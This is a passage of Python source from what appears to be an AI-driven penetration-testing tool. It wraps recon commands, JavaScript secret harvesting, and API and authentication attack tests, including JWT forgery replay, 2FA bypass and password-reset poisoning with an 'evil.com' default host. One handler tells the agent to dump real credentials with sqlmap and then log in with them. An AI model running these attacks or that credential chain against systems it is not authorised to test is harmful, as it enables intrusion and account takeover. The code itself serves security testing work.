                    sinks.append(f"{d.get('sink', '?')}"
                                 f"{' [HIGH]' if d.get('high_risk') else ''}"
                                 f"{' src-nearby' if d.get('source_nearby') else ''} in {fn}")
                for r in jsa._extract_routes(scan):
                    routes.add(r if isinstance(r, str) else str(r))
                for pm in jsa._find_postmessage(scan):
                    if pm.get("potentially_vulnerable"):
                        pmsg.append(f"postMessage handler without origin validation in {fn}")
                sm = jsa._check_source_map(ju, content)
                if isinstance(sm, dict) and (sm.get("exposed") or sm.get("has_source_map") or sm.get("url")):
                    smaps.append(sm.get("url") or (ju + ".map"))
            except Exception as _ae:
                logger.debug(f"[js] analyze {fn} failed: {_ae}")
        # SOURCE-MAP RECONSTRUCTION: a live .map usually embeds the ORIGINAL de-minified source in
        # sourcesContent — the richest harvest (real variable names, full endpoint strings, comments,
        # stray secrets). Pull it and re-run secret/endpoint/route extraction on the real source.
        recovered_srcs = 0
        for smurl in list(dict.fromkeys(smaps))[:6]:
            try:
                mp = sess.get(smurl, timeout=15, verify=False).json()
            except Exception:
                continue
            srcs = mp.get("sourcesContent") or []
            names = mp.get("sources") or []
            for idx, src in enumerate(srcs):
                if not isinstance(src, str) or not src.strip():
                    continue
                recovered_srcs += 1
                sfn = (names[idx] if idx < len(names) else f"src{idx}").split("/")[-1][:40]
                try:
                    for s in jsa._scan_secrets(src):
                        secrets.append(f"{s.get('type', 'secret')}: "
                                       f"{(s.get('preview') or s.get('value') or '')[:40]} in {sfn} (sourcemap)")
                    endpoints.extend(jsa._extract_endpoints(src))
                    for r in jsa._extract_routes(src):
                        routes.add(r if isinstance(r, str) else str(r))
                except Exception:
                    pass
        endpoints = list(dict.fromkeys(endpoints))
        secrets = list(dict.fromkeys(secrets))
        out = [f"[js] {len(js_urls)} JS files | {len(secrets)} secrets | {len(endpoints)} endpoints | "
               f"{len(sinks)} DOM-XSS sinks | {len(pmsg)} risky postMessage | {len(smaps)} source-maps | "
               f"deobfuscated {len(deobfd)} | recovered {recovered_srcs} original source(s)"]
        for s in secrets[:15]:
            out.append(f"  [!!!] SECRET: {s}")
        for sm in smaps[:5]:
            out.append(f"  [!] SOURCE MAP EXPOSED (original source recoverable): {sm}")
        for d in sinks[:12]:
            out.append(f"  [dom-xss] {d}")
        for p in pmsg[:6]:
            out.append(f"  [postmessage] {p}")
        for ep in endpoints[:30]:
            out.append(f"  endpoint: {ep}")
        for r in list(routes)[:15]:
            out.append(f"  spa-route: {r}")
        # WIRING: feed JS-discovered endpoints + SPA routes into the web_audit active-scan pool
        # (self._discovered_requests -> extra_requests) so they get ACTIVELY tested, not just printed
        # to the LLM. Relative endpoints are resolved against the page URL; _ingest scopes + dedups.
        try:
            from urllib.parse import urljoin as _uj
            _abs = [(_e if _e.startswith(("http://", "https://")) else _uj(url, _e))
                    for _e in (list(endpoints) + list(routes)) if isinstance(_e, str) and _e.strip()]
            _n = self._ingest_browser_requests({"links": _abs})
            if _n:
                out.append(f"  [+] queued {_n} JS-discovered endpoint(s)/route(s) for active web_audit testing")
        except Exception as _we:
            logger.debug(f"[js] endpoint wiring failed: {_we}")
        return True, "\n".join(out)

    def _unpack_packed(self, content: str) -> str:
        """Deterministically unpack a Dean-Edwards p,a,c,k,e,d eval() packer (the most common JS
        obfuscation) WITHOUT executing any JS: substitute each base-radix token in the payload with
        its dictionary word. Returns unpacked source, or the original if it isn't a recognized packer."""
        try:
            import string
            m = re.search(r"\}\s*\(\s*'(.*?)'\s*,\s*(\d+)\s*,\s*(\d+)\s*,\s*'(.*?)'\.split\('\|'\)", content, re.S)
            if not m:
                return content
            payload = m.group(1).encode().decode("unicode_escape")
            radix, words = int(m.group(2)), m.group(4).split("|")
            digits = string.digits + string.ascii_lowercase

            def _val(tok):
                n = 0
                for ch in tok:
                    d = digits.find(ch.lower())
                    if d < 0 or d >= radix:
                        return -1
                    n = n * radix + d
                return n

            def _repl(mm):
                v = _val(mm.group(0))
                return words[v] if 0 <= v < len(words) and words[v] else mm.group(0)

            return re.sub(r"\b\w+\b", _repl, payload)
        except Exception:
            return content

    # -- DNS Recon (wire osint_tools) --
    # -- M13: OSINT Tools --
    def _tool_shodan_search(self, args: dict) -> tuple[bool, str]:
        """Search Shodan for host information (requires SHODAN_API_KEY)."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        target = self._sanitize_shell_arg(target)
        api_key = config.osint.shodan_api_key
        if not api_key:
            # Fallback: use curl to shodan without API
            out, err, code = self._ssh(
                f"curl -s 'https://internetdb.shodan.io/{target}' 2>/dev/null",
                timeout=30)
            return True, f"Shodan InternetDB:\n{self._truncate(out or err)}"
        
        out, err, code = self._ssh(
            f"curl -s 'https://api.shodan.io/shodan/host/{target}?key={api_key}' 2>/dev/null",
            timeout=30)
        return True, f"Shodan:\n{self._truncate(out or err)}"

    def _tool_wayback_urls(self, args: dict) -> tuple[bool, str]:
        """Fetch historical URLs from Wayback Machine."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        target = self._sanitize_shell_arg(target)
        out, err, code = self._ssh(
            f"echo '{target}' | waybackurls 2>/dev/null | head -100 || "
            f"curl -s 'https://web.archive.org/cdx/search/cdx?url={target}/*&output=text&fl=original&collapse=urlkey&limit=100' 2>/dev/null",
            timeout=60)
        return True, f"Wayback URLs:\n{self._truncate(out or err)}"

    def _tool_theharvester(self, args: dict) -> tuple[bool, str]:
        """Harvest emails, subdomains from public sources."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        target = self._sanitize_shell_arg(target)
        out, err, code = self._ssh(
            f"theHarvester -d {target} -b google,bing,crtsh -l 200 2>/dev/null || "
            f"echo 'theHarvester not available'",
            timeout=120)
        return True, self._truncate(out or err)

    def _tool_dns_recon(self, args: dict) -> tuple[bool, str]:
        """Perform DNS reconnaissance including zone transfer testing."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        target = self._sanitize_shell_arg(target)
        
        out, err, code = self._ssh(
            f"dnsrecon -d {target} -t std 2>/dev/null && "
            f"echo '---ZONE TRANSFER---' && "
            f"dnsrecon -d {target} -t axfr 2>/dev/null || "
            f"dig ANY {target} +noall +answer 2>/dev/null",
            timeout=60)
        
        result = out or err or ""
        analysis = []
        if "zone transfer" in result.lower() and "successful" in result.lower():
            analysis.append("[!!!] DNS ZONE TRANSFER POSSIBLE!")
        
        return True, "\n".join(analysis) + f"\n{self._truncate(result)}"

    # -- M12: Set Auth Cookies --
    def _tool_set_auth(self, args: dict) -> tuple[bool, str]:
        """Set authentication cookies/headers for authenticated scanning."""
        cookies_str = args.get("cookies", "")
        headers_str = args.get("headers", "")
        
        if cookies_str:
            for cookie in cookies_str.split(";"):
                cookie = cookie.strip()
                if "=" in cookie:
                    k, v = cookie.split("=", 1)
                    self._auth_cookies[k.strip()] = v.strip()
        
        if headers_str:
            for header in headers_str.split("|"):
                header = header.strip()
                if ":" in header:
                    k, v = header.split(":", 1)
                    self._auth_headers[k.strip()] = v.strip()
        
        # M12: Propagate auth to engine
        if hasattr(self, '_engine_ref') and self._engine_ref:
            self._engine_ref._auth_cookies.update(self._auth_cookies)
            self._engine_ref._auth_headers.update(self._auth_headers)
        
        result = f"Auth configured: {len(self._auth_cookies)} cookies, {len(self._auth_headers)} headers"
        return True, result

    # -- Login and capture session --
    def _tool_login_and_scan(self, args: dict) -> tuple[bool, str]:
        """Login to target and capture session for authenticated scanning."""
        login_url = self._validate_url(args.get("url", ""))
        if not login_url:
            return False, "ERROR: Invalid URL"
        username = args.get("username", "")
        password = args.get("password", "")
        # Reject obvious placeholder credentials (but allow if they appear in findings/dump)
        placeholders = {"dumped_username", "dumped_password", "placeholder", "example",
                       "username", "passwd"}
        if username.lower() in placeholders and password.lower() in placeholders:
            return False, (
                f"REJECTED: Credentials '{username}'/'{password}' look like placeholders. "
                f"To use login_and_scan, first run sqlmap_dump to extract REAL credentials "
                f"from the database, then use those actual credentials."
            )
        username_field = args.get("username_field", "username")
        password_field = args.get("password_field", "password")
        
        # Per-scan unique jar/header files so concurrent scans don't clobber each other on Kali.
        _cj = f"/tmp/scanner_cookies_{self._tmp_tag}.txt"
        _hj = f"/tmp/scanner_headers_{self._tmp_tag}.txt"
        out, err, code = self._ssh(
            f"curl -s -c {_cj} -L -X POST {self._sanitize_shell_arg(login_url)} "
            f"-d {self._sanitize_shell_arg(f'{username_field}={username}&{password_field}={password}')} "
            f"-D {_hj} 2>/dev/null && "
            f"cat {_cj} 2>/dev/null",
            timeout=30)
        
        resp = out or err or ""
        # Parse cookies from cookie jar
        for line in resp.split("\n"):
            parts = line.strip().split("\t")
            if len(parts) >= 7 and not line.startswith("#"):
                cookie_name = parts[5]
                cookie_value = parts[6]
                self._auth_cookies[cookie_name] = cookie_value
        
        # M12: Propagate auth to engine
        if hasattr(self, '_engine_ref') and self._engine_ref:
            self._engine_ref._auth_cookies.update(self._auth_cookies)
            self._engine_ref._auth_headers.update(self._auth_headers)
        
        cookies_found = len(self._auth_cookies)
        result = f"Login attempted at {login_url}\nCookies captured: {cookies_found}\n"
        if cookies_found > 0:
            result += f"Cookie names: {', '.join(self._auth_cookies.keys())}\n"
            result += "Session authenticated. Subsequent requests will include these cookies."
        else:
            result += "No session cookies captured. Login may have failed."
        return True, result

    # ── API Security Tool Handlers (Phase C) ──

    def _tool_api_discover(self, args: dict) -> tuple[bool, str]:
        """Discover OpenAPI/Swagger specification for the target."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        api = self._get_api_tool()
        if not api:
            return False, "APISecurityTool not available."
        headers = {k: v for k, v in (self._auth_headers or {}).items()}
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        result = api.discover_spec(url, headers=headers if headers else None)
        return result.success, f"[API Spec Discovery]\n{result.stdout[:3000]}"

    def _tool_api_bola(self, args: dict) -> tuple[bool, str]:
        """Test for BOLA/IDOR — broken object level authorization."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        api = self._get_api_tool()
        if not api:
            return False, "APISecurityTool not available."
        id_param = args.get("param", args.get("id_param", "id"))
        valid_id = args.get("valid_id", "1")
        headers = dict(self._auth_headers)
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        result = api.test_bola(url, id_param=id_param, valid_id=str(valid_id),
                               headers=headers if headers else None)
        vuln = result.parsed_data.get("vulnerable", False) if result.parsed_data else False
        prefix = "[!!!] BOLA CONFIRMED" if vuln else "[*] BOLA not detected"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_api_bfla(self, args: dict) -> tuple[bool, str]:
        """Test for BFLA — broken function level authorization."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        api = self._get_api_tool()
        if not api:
            return False, "APISecurityTool not available."
        headers = dict(self._auth_headers)
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        result = api.test_bfla(url, user_headers=headers if headers else None)
        vuln = result.parsed_data.get("vulnerable", False) if result.parsed_data else False
        prefix = "[!!!] BFLA CONFIRMED" if vuln else "[*] BFLA not detected"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_api_ratelimit(self, args: dict) -> tuple[bool, str]:
        """Test API rate limit bypass techniques."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        api = self._get_api_tool()
        if not api:
            return False, "APISecurityTool not available."
        method = re.sub(r'[^A-Z]', '', args.get("method", "GET").upper()) or "GET"
        headers = dict(self._auth_headers)
        result = api.test_rate_limit_bypass(url, method=method,
                                            headers=headers if headers else None)
        vuln = result.parsed_data.get("bypass_found", False) if result.parsed_data else False
        prefix = "[!!!] RATE LIMIT BYPASS FOUND" if vuln else "[*] Rate limit bypass not found"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_api_mass_assign(self, args: dict) -> tuple[bool, str]:
        """Test for mass assignment vulnerabilities."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        api = self._get_api_tool()
        if not api:
            return False, "APISecurityTool not available."
        method = re.sub(r'[^A-Z]', '', args.get("method", "PUT").upper()) or "PUT"
        headers = dict(self._auth_headers)
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        result = api.test_mass_assignment(url, method=method,
                                          headers=headers if headers else None)
        vuln = result.parsed_data.get("vulnerable", False) if result.parsed_data else False
        prefix = "[!!!] MASS ASSIGNMENT VULNERABILITY FOUND" if vuln else "[*] Mass assignment not detected"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_api_full_scan(self, args: dict) -> tuple[bool, str]:
        """Run full API security scan (spec discovery + BOLA + BFLA + rate limit + mass assign)."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        api = self._get_api_tool()
        if not api:
            return False, "APISecurityTool not available."
        headers = dict(self._auth_headers)
        if self._auth_cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
        result = api.full_scan(url, headers=headers if headers else None)
        return result.success, self._truncate(result.stdout)

    # ── Auth Attack Tool Handlers (Phase D) ──

    def _tool_auth_jwt_none(self, args: dict) -> tuple[bool, str]:
        """Test JWT 'none' algorithm bypass — forge none-alg variants and REPLAY them against the
        target so the server's ACCEPTANCE of an unsigned token is what confirms the vuln (the tool
        used to only forge and never replay, so it always reported 'failed')."""
        token = args.get("token", "")
        url = self._validate_url(args.get("url", "")) or ""
        if not token:
            return False, "ERROR: No JWT token provided. Use jwt_test first to extract a token."
        auth = self._get_auth_tool()
        if not auth:
            return False, "AuthAttackTool not available."
        result = auth.jwt_none_attack(token)
        try:
            variants = (json.loads(result.stdout) or {}).get("variants", [])
        except Exception:
            variants = []
        if not variants:
            return True, f"[*] JWT none forging failed\n{result.stdout[:1500]}"
        if not url:
            return True, ("[*] JWT none variants forged but NOT confirmed — pass a protected 'url' to "
                          f"replay them and confirm server acceptance.\n{result.stdout[:1200]}")
        rep = auth.jwt_test_endpoint(url, variants[:8], headers=(self._auth_headers or None))
        accepted = (rep.parsed_data or {}).get("accepted", [])
        if accepted:
            return True, ("[!!!] JWT NONE ALGORITHM VULNERABLE — server ACCEPTED an unsigned forged "
                          f"token ({len(accepted)} variant(s) returned 2xx) at {url}\n{rep.stdout[:1500]}")
        return True, (f"[*] JWT none NOT exploitable — server rejected all forged variants at {url}\n"
                      f"{rep.stdout[:1000]}")

    def _tool_auth_jwt_alg(self, args: dict) -> tuple[bool, str]:
        """Test JWT algorithm confusion (RS256→HS256 / JWK injection) — forge variants and REPLAY
        them against the target so acceptance confirms the vuln."""
        token = args.get("token", "")
        url = self._validate_url(args.get("url", "")) or ""
        if not token:
            return False, "ERROR: No JWT token provided."
        auth = self._get_auth_tool()
        if not auth:
            return False, "AuthAttackTool not available."
        public_key = args.get("public_key", "")
        result = auth.jwt_alg_confusion(token, public_key=public_key if public_key else None)
        variants = [v.get("token", "") for v in (result.parsed_data or {}).get("variants", []) if v.get("token")]
        if not variants:
            return True, f"[*] JWT alg-confusion forging produced no variants\n{result.stdout[:1200]}"
        if not url:
            return True, ("[*] JWT alg-confusion variants forged but NOT confirmed — pass a protected "
                          f"'url' to replay them.\n{result.stdout[:1200]}")
        rep = auth.jwt_test_endpoint(url, variants[:8], headers=(self._auth_headers or None))
        accepted = (rep.parsed_data or {}).get("accepted", [])
        if accepted:
            return True, ("[!!!] JWT ALGORITHM CONFUSION CONFIRMED — server ACCEPTED a forged token "
                          f"({len(accepted)} variant(s) returned 2xx) at {url}\n{rep.stdout[:1500]}")
        return True, (f"[*] JWT alg confusion NOT confirmed — server rejected all forged variants at "
                      f"{url}\n{rep.stdout[:1000]}")

    def _tool_auth_oauth_state(self, args: dict) -> tuple[bool, str]:
        """Test OAuth state parameter bypass (CSRF on OAuth)."""
        auth_url = self._validate_url(args.get("url", args.get("auth_url", ""))) or ""
        if not auth_url:
            return False, "ERROR: No OAuth authorization URL provided."
        auth = self._get_auth_tool()
        if not auth:
            return False, "AuthAttackTool not available."
        client_id = args.get("client_id", "")
        redirect_uri = args.get("redirect_uri", "")
        result = auth.oauth_state_bypass(auth_url, client_id=client_id,
                                         redirect_uri=redirect_uri)
        vuln = result.parsed_data.get("vulnerable", False) if result.parsed_data else False
        prefix = "[!!!] OAUTH STATE BYPASS CONFIRMED" if vuln else "[*] OAuth state bypass not confirmed"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_auth_pwd_reset(self, args: dict) -> tuple[bool, str]:
        """Test password reset poisoning via Host header."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        auth = self._get_auth_tool()
        if not auth:
            return False, "AuthAttackTool not available."
        email = args.get("email", "attacker@evil.com")
        evil_host = args.get("evil_host", "evil.com")
        result = auth.password_reset_poisoning(url, email=email)
        vuln = result.parsed_data.get("vulnerable", False) if result.parsed_data else False
        prefix = "[!!!] PASSWORD RESET POISONING CONFIRMED" if vuln else "[*] Password reset poisoning not confirmed"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_auth_2fa_bypass(self, args: dict) -> tuple[bool, str]:
        """Test 2FA bypass techniques."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        auth = self._get_auth_tool()
        if not auth:
            return False, "AuthAttackTool not available."
        cookie = args.get("session_cookie", next(iter(self._auth_cookies.values()), ""))
        result = auth.test_2fa_bypass(url, session_cookie=cookie)
        vuln = result.parsed_data.get("vulnerable", False) if result.parsed_data else False
        prefix = "[!!!] 2FA BYPASS CONFIRMED" if vuln else "[*] 2FA bypass not confirmed"
        return True, f"{prefix}\n{result.stdout[:2000]}"

    def _tool_auth_session_fix(self, args: dict) -> tuple[bool, str]:
        """Test for session fixation vulnerability."""
        login_url = self._validate_url(args.get("url", args.get("login_url", ""))) or ""
        protected_url = self._validate_url(args.get("protected_url", login_url)) or login_url
        if not login_url:
            return False, "ERROR: No login URL provided."
        auth = self._get_auth_tool()
        if not auth:
            return False, "AuthAttackTool not available."
        result = auth.test_session_fixation(login_url, protected_url=protected_url)
        vuln = result.parsed_data.get("vulnerable", False) if result.parsed_data else False
        prefix = "[!!!] SESSION FIXATION CONFIRMED" if vuln else "[*] Session fixation not confirmed"
        return True, f"{prefix}\n{result.stdout[:2000]}"
